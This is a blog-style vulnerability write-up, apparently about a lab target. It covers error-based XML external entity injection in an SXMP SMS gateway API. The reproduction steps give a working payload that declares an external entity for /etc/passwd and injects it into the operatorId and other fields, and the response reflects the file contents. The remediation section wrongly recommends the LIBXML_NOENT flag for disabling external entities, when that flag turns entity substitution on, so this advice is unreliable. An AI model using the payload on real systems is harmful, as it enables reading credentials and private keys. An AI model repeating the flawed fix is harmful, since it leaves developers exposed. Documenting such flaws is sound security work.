---
title: "XXE via SXMP SMS API — File Read via Error-Based Reflection (operatorId)"
date: 2026-11-15
slug: "sms"
categories: ["XML External Entity"]
author: "Bhagirath Saxena"
cover:
  image: "cover.png"
  relative: true
description: "XXE via SXMP SMS API — File Read via Error-Based Reflection (operatorId) Description Affected URL: https://sms.pwnedbox.site/index.php The CloudSMS gateway exposes an SXMP XML-based API endpoint that..."
summary: "XXE via SXMP SMS API — File Read via Error-Based Reflection (operatorId) Description Affected URL: https://sms.pwnedbox.site/index.php The CloudSMS gateway exposes an SXMP XML-based API endpoint that..."
ShowToc: true
TocOpen: false
---
XXE via SXMP SMS API — File Read via Error-Based Reflection (operatorId)

## Description
**Affected URL:** https://sms.pwnedbox.site/index.php

The CloudSMS gateway exposes an SXMP XML-based API endpoint that
accepts SMS delivery requests as text/xml. The XML parser processes
external entity declarations without restriction. By injecting a
DOCTYPE with an external entity referencing a local file, an attacker
can read arbitrary server files.

In this case, the file contents are reflected inside an XML error
message rather than a success response — an error-based XXE variant.
When the external entity value is placed in the &lt;operatorId&gt; field
(which expects an integer), the parser expands the entity first, then
the application throws a type conversion error that includes the full
file contents in the error message attribute, exposing them in the
response.

## Steps to Reproduce
1. Log in to CloudSMS at https://sms.pwnedbox.site/ and use the
   Send Message form to compose any SMS. Intercept the POST request
   to /index.php in Burp Suite.
   Normal request body (SXMP format):
   &lt;?xml version="1.0" encoding="ISO-8859-1"?&gt;
   &lt;operation type="deliver"&gt;
     &lt;account username="sxmp_user" password="key"/&gt;
     &lt;deliverRequest referenceId="REF..."&gt;
       &lt;operatorId&gt;40404&lt;/operatorId&gt;
       &lt;sourceAddress type="network"&gt;40404&lt;/sourceAddress&gt;
       &lt;destinationAddress type="international"&gt;+1555012345&lt;/destinationAddress&gt;
       &lt;text encoding="ISO-8859-1"&gt;Your verification code is 847291&lt;/text&gt;
     &lt;/deliverRequest&gt;
   &lt;/operation&gt;
2. Send the intercepted request to Repeater.
3. Replace the body with the following XXE payload:
   &lt;?xml version="1.0" encoding="ISO-8859-1"?&gt;
   &lt;!DOCTYPE foo [ &lt;!ENTITY payload SYSTEM "file:///etc/passwd"&gt; ]&gt;
   &lt;operation type="deliver"&gt;
     &lt;account username="sxmp_user" password="key"/&gt;
     &lt;deliverRequest referenceId="REF179618555267"&gt;
       &lt;operatorId&gt;&payload;&lt;/operatorId&gt;
       &lt;sourceAddress type="network"&gt;&payload;&lt;/sourceAddress&gt;
       &lt;destinationAddress type="international"&gt;&payload;&lt;/destinationAddress&gt;
       &lt;text encoding="ISO-8859-1"&gt;&payload;&lt;/text&gt;
     &lt;/deliverRequest&gt;
   &lt;/operation&gt;
4. Send the request. The response returns an XML error reflecting the
   full contents of /etc/passwd inside the error message attribute:
   &lt;error code="1010" message="Unable to convert [root:x:0:0:...
   full /etc/passwd contents...] to an integer for [operatorId]"/&gt;

## POC (Proof of Concept)
![](poc1.png)
![](poc2.png)

## Impact
An unauthenticated or authenticated attacker can read arbitrary local
files from the server via error-based XXE. The full /etc/passwd was
exfiltrated through the XML error message without needing a success
response. This technique can be extended to read application config,
credentials, and private keys stored on the server.

## Remediation
1. Disable external entity processing in the XML parser —
   use LIBXML_NOENT | LIBXML_NONET flags or equivalent for the
   parser in use.
2. Disable DOCTYPE declarations entirely if not required by
   the SXMP protocol implementation.
3. Suppress verbose error messages — never reflect raw field
   values in error responses, as this enables error-based
   data exfiltration even when success responses are sanitized.
